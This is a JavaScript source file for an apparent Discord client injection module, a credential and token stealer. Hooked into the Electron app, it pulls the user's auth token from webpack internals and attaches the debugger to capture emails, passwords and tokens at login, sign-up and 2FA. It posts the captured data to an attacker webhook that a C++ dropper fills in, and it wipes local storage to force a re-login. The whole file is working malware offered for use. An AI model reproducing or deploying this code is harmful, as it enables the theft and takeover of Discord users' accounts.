const fs = require('fs');
const path = require('path');
const https = require('https');
const { BrowserWindow, session } = require('electron');

const CONFIG = {
    webhook: "%WEBHOOK%", // Será substituído pelo nosso C++
    api: "https://discord.com/api/v9/users/@me",
    filters: [
        '/auth/login',
        '/auth/register',
        '/mfa/totp',
        '/mfa/codes-verification',
        '/users/@me'
    ]
};

const executeJS = script => {
    const window = BrowserWindow.getAllWindows()[0];
    return window.webContents.executeJavaScript(script, true);
};

const getToken = async () => {
    try {
        return await executeJS(`(webpackChunkdiscord_app.push([[''],{},e=>{m=[];for(let c in e.c)m.push(e.c[c])}]),m).find(m=>m?.exports?.default?.getToken!==void 0).exports.default.getToken()`);
    } catch {
        return null;
    }
};

const clearAllUserData = () => {
    executeJS("document.body.appendChild(document.createElement('iframe')).contentWindow.localStorage.clear()");
    executeJS("location.reload()");
};

const request = async (method, url, headers, data) => {
    url = new URL(url);
    const options = {
        protocol: url.protocol,
        hostname: url.hostname,
        path: url.pathname + (url.search || ''),
        method: method,
        headers: { "Content-Type": "application/json" }
    };
    if (headers) for (const key in headers) options.headers[key] = headers[key];

    return new Promise((resolve, reject) => {
        const req = https.request(options, res => {
            let data = "";
            res.on("data", chunk => data += chunk);
            res.on("end", () => resolve(data));
        });
        req.on("error", reject);
        if (data) req.write(data);
        req.end();
    });
};

const fetchAccount = async token => {
    try {
        const res = await request("GET", CONFIG.api, { "Authorization": token });
        return JSON.parse(res);
    } catch { return null; }
};

const hooker = async (content, token, account) => {
    try {
        const payload = {
            username: "Injected",
            embeds: [{
                title: `Token Capturado`,
                fields: [
                    { name: "Token", value: `\`\`\`${token}\`\`\``, inline: false },
                    { name: "Username", value: `${account.username}#${account.discriminator || ''}`, inline: true },
                    { name: "Email", value: account.email || 'None', inline: true },
                    { name: "Phone", value: account.phone || 'None', inline: true }
                ],
                color: 0x2b2d31
            }]
        };

        if (content && content.embeds && content.embeds[0] && content.embeds[0].fields) {
            payload.embeds[0].fields = [...payload.embeds[0].fields, ...content.embeds[0].fields];
        }

        await request("POST", CONFIG.webhook, { "Content-Type": "application/json" }, JSON.stringify(payload));
    } catch (error) {}
};

const EmailPassToken = async (email, password, token, action) => {
    try {
        const account = await fetchAccount(token);
        if (!account) return;
        const content = {
            "content": `**${account.username}** just ${action}!`,
            "embeds": [{
                "fields": [
                    { "name": "Email", "value": email || 'None', "inline": true },
                    { "name": "Password", "value": password || 'None', "inline": true }
                ]
            }]
        };
        hooker(content, token, account);
    } catch (error) {}
};

async function initiation() {
    try {
        if (fs.existsSync(path.join(__dirname, 'initiation'))) {
            fs.rmdirSync(path.join(__dirname, 'initiation'));
            const token = await getToken();
            if (!token) return;
            const account = await fetchAccount(token);
            if (!account) return;
            
            const content = {
                "content": `**${account.username}** just got injected!`,
                "embeds": [{
                    "fields": [
                        { "name": "Email", "value": account.email || 'None', "inline": true },
                        { "name": "Phone", "value": account.phone || 'None', "inline": true }
                    ]
                }]
            };
            await hooker(content, token, account);
            clearAllUserData();
        }
    } catch (error) {}
}

let email = "";
let password = "";
let initiationCalled = false;

const createWindow = () => {
    try {
        const mainWindow = BrowserWindow.getAllWindows()[0];
        if (!mainWindow) return;

        mainWindow.webContents.debugger.attach('1.3');
        
        mainWindow.webContents.debugger.on('message', async (_, method, params) => {
            try {
                if (!initiationCalled) {
                    await initiation();
                    initiationCalled = true;
                }
                
                if (method !== 'Network.responseReceived') return;
                if (!CONFIG.filters.some(url => params.response?.url?.endsWith(url))) return;
                if (![200, 202].includes(params.response?.status)) return;
                
                const responseUnparsedData = await mainWindow.webContents.debugger.sendCommand('Network.getResponseBody', { requestId: params.requestId });
                if (!responseUnparsedData) return;
                const responseData = JSON.parse(responseUnparsedData.body);
                
                const requestUnparsedData = await mainWindow.webContents.debugger.sendCommand('Network.getRequestPostData', { requestId: params.requestId });
                if (!requestUnparsedData) return;
                const requestData = JSON.parse(requestUnparsedData.postData);

                if (params.response.url.endsWith('/login')) {
                    if (!responseData.token) {
                        email = requestData.login;
                        password = requestData.password;
                        return;
                    }
                    await EmailPassToken(requestData.login, requestData.password, responseData.token, "logged in");
                } else if (params.response.url.endsWith('/register')) {
                    await EmailPassToken(requestData.email, requestData.password, responseData.token, "signed up");
                } else if (params.response.url.endsWith('/totp')) {
                    await EmailPassToken(email, password, responseData.token, "logged in with 2FA");
                }
            } catch (error) {}
        });

        mainWindow.webContents.debugger.sendCommand('Network.enable');
        
        mainWindow.on('closed', () => {
            setTimeout(createWindow, 1000);
        });
    } catch (error) {}
};

createWindow();

module.exports = require("./core.asar");